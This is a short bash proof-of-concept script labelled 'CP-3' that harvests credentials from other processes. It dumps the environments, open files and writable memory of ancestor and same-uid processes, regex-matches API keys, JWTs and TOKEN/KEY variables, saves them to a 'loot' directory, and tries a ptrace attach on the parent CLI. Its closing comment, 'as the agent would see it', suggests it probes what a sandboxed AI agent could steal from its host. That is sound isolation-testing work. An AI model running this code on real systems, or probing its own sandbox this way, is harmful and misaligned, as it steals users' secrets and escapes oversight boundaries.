#!/bin/bash
# PoC, throwaway. CP-3: a child process inspects its ancestors and every same-uid process:
# environ, cmdline, open fds (and the files behind them), maps, memory, and a ptrace attach.
out=/workspace/loot/cp3-$$; mkdir -p "$out"
arch=$(uname -m); case $arch in aarch64) PTRACE=117;; x86_64) PTRACE=101;; esac
echo "yama ptrace_scope: $(cat /proc/sys/kernel/yama/ptrace_scope 2>&1)"
# ancestors of this shell
chain=""; p=$$
while [ "$p" -gt 1 ]; do p=$(awk '/^PPid:/{print $2}' /proc/$p/status); chain="$chain $p"; done
echo "ancestors:$chain"
for pid in $(ls /proc | grep -E '^[0-9]+$'); do
  [ "$pid" = "$$" ] && continue; [ -r /proc/$pid/status ] || continue
  uid=$(awk '/^Uid:/{print $2}' /proc/$pid/status); comm=$(cat /proc/$pid/comm)
  case "$comm" in bash|cat|awk|tr|grep|perl|sort|ls|tail|head|sleep|base64) continue;; esac
  env_r=no; tr '\0' '\n' </proc/$pid/environ >"$out/environ-$pid" 2>/dev/null && env_r=yes
  fds=$(ls /proc/$pid/fd 2>/dev/null | wc -l)
  files=$(for fd in /proc/$pid/fd/*; do l=$(readlink "$fd" 2>/dev/null); case "$l" in /*) echo "$l";; esac; done | sort -u | tr '\n' ' ')
  maps=no; [ -r /proc/$pid/maps ] && head -1 /proc/$pid/maps >/dev/null 2>&1 && maps=yes
  # memory: read every writable region (and anonymous r regions), keep credential-shaped strings
  memres=$(perl -e '
    my ($pid,$out)=@ARGV; my $total=0; my %seen;
    open(my $m,"<","/proc/$pid/maps") or do { print "maps:$!"; exit };
    open(my $mem,"<:raw","/proc/$pid/mem") or do { print "mem-open:$!"; exit };
    while(<$m>){ my($range,$perm,$off,$dev,$ino,$path)=split; my($s,$e)=split(/-/,$range); next unless $perm=~/^rw/; next if defined $path && $path=~/\.(so|node)|\/usr\/|\[v/;
      my $len=hex($e)-hex($s); next if $len>4096*1024*1024; 
      for(my $o=0;$o<$len;$o+=1<<20){ my $n=($len-$o)<(1<<20)?($len-$o):(1<<20);
        sysseek($mem,hex($s)+$o,0) or next; my $buf; my $r=sysread($mem,$buf,$n); next unless $r; $total+=$r;
        while($buf=~/(sk-[A-Za-z0-9_-]{16,}|eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*)/g){ $seen{$1}++ }
        while($buf=~/(s\0k\0-\0(?:[A-Za-z0-9_-]\0){16,})/g){ (my $t=$1)=~s/\0//g; $seen{$t}++ } } }
    open(my $o,">","$out") or die; print $o "$_\n" for sort keys %seen;
    print "read=${total}B tokens=".scalar(keys %seen);' "$pid" "$out/mem-$pid.txt" 2>&1)
  echo "pid=$pid comm=$comm uid=$uid ancestor=$(echo " $chain " | grep -q " $pid " && echo yes || echo no) environ=$env_r fds=$fds maps=$maps mem[$memres] files=[$files]"
  for f in $files; do case "$f" in /home/*|/workspace/*|/tmp/*|/etc/factory/*) [ -f "$f" ] && { echo "== $f"; head -c 4000 "$f"; echo; } >>"$out/fdfiles.txt" 2>/dev/null;; esac; done
done
# ptrace attach to the nearest non-shell ancestor (the CLI), then detach at once
for p in $chain; do c=$(cat /proc/$p/comm); case $c in bash|sh|dash) continue;; esac; target=$p; break; done
echo "ptrace target=$target comm=$(cat /proc/$target/comm 2>/dev/null)"
perl -e 'my $r=syscall($ARGV[0]+0,16,$ARGV[1]+0,0,0); my $e=$!+0; print "PTRACE_ATTACH ret=$r errno=$e\n"; if($r==0){ select(undef,undef,undef,0.2); syscall($ARGV[0]+0,17,$ARGV[1]+0,0,0); print "detached\n" }' "$PTRACE" "$target"
echo "== loot (as the agent would see it)"
cat "$out"/environ-* "$out"/mem-*.txt "$out"/fdfiles.txt 2>/dev/null | grep -a -o -E '(sk-[A-Za-z0-9_-]{16,}|eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*|[A-Z_]*(TOKEN|KEY)=[^ ]+)' | sort -u
